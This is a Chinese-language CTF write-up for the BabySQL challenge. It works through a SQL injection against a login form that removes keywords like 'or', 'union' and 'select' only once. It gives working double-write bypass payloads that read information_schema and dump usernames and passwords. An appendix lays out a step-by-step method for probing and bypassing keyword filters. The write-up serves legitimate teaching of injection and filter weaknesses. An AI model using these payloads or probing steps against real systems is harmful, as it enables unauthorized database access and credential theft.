**[极客大挑战 2019]BabySQL**

**观察：**

这道题考察的是 SQL 注入，我们先用`'`探测，的确有 SQL 注入。于是我们用万能探测。

    1' or 1=1-- -

发现其回显'1=1-- -' and password='1234'' 。

于是基本可以判断，`or`被服务器的过滤逻辑删掉了。此时我们可以考虑“双写绕过”，“编码绕过”，“等价绕过”，“等价替换绕过”，“点号的绕过”等。在多次尝试后，发现它还过滤了`*`,`and`,`by`等，只有`双写绕过`能成功绕过过滤逻辑。



**利用：**

    admin' oorrder bbyy 3-- -    //探测查询结果的列数

```
1' union select 1,database(),3-- -   //探测数据库名称
发现union,select疑似也被过滤删掉了，同样尝试双写过滤:
1' ununionion selselectect 1,database(),3-- -
成功。
```

    1' ununionion selselectect 1,group_concat(column_name),3 frfromom infoorrmation_schema.columns whwhereere table_name='b4bsql' aandnd table_schema=database()-- -
    //探测列名

```
1' ununionion selselectect 1,group_concat(username,'~',passwoorrd),3 frfromom geek.b4bsql-- -
//获取内容
```





附：

1. 那假如说这道题目是双写绕过，编码绕过，等价绕过等等的组合体呢？

   如果出现这样的情况，就可以按照下列的顺序判断：

   | 要确认的问题              | 测试思路                                                 | 得到的结论                                     |
   | ------------------------- | -------------------------------------------------------- | ---------------------------------------------- |
   | 过滤是在请求层还是 SQL 层 | 看是 403/统一“Error”，还是 MariaDB 具体语法错误          | 判断是否还能用 SQL 报错作为反馈                |
   | 是删除整个单词还是子串    | 用 `order`、`information` 这类“关键字中包含敏感子串”的词 | 子串过滤会被误伤，如 `information` 中的 `or`   |
   | 删除一遍还是反复删除      | 试 `oorr`、`uunionnion`                                  | 成功说明只扫描一遍，删除后不再复查             |
   | 是否过滤空格              | 分别试 `/**/`、Tab、换行、多个空格                       | 找到能分隔关键字的写法                         |
   | 是否过滤关键字            | 每次只改 `union`、`select`、`from` 中的一个              | 哪处改完错误消失，就是哪处命中规则             |
   | 编码有没有用              | 看程序是在解码前还是解码后过滤                           | 在 `$_GET` 上过滤时，普通 URL 编码通常不会绕过 |

   关键原则在于控制变量。

   可以用到的工具有 bp , sqlmap , python探测脚本等。

2. 输入到执行的链路 ：

   ```代码块
   浏览器输入
      ↓  发送 HTTP 请求
   请求参数 username=...
      ↓  PHP / WAF 检查、过滤
   拼成 SQL 语句
      ↓
   MariaDB 解析并执行 SQL
   ```

   **请求层：**

   指 Web 程序或 WAF 在处理 HTTP 请求时，对参数进行检查查或修改。它只是对参数文本做删除、替换或拦截，不一定懂 SQL 。如果这一层直接返回 403，WAF 拦截页或统一“Error”，说明请求还没到数据库就被拦住了。

   **SQL 层：**

   指 MariaDB 真正收到最终 SQL 后，解析语法并执行。说明请求已经通过了前面的过滤，到达了 SQL 层，但它能间接反映请求层删掉了什么。

   **字串：**

   即一个字符串中连续的一段字符，不要求它是独立的单词。

   例如`or`是这些字符串的子串：

   ```代码块
   order         → 包含 or
   information   → 包含 or
   password      → 包含 or
   ```

   整词过滤：只删除独立的`or`，一般不会影响`order`

   子串过滤：只要看到连续字符`or`就过滤，连`order`也会被改成`der`。

   本题中的过滤就是子串过滤。
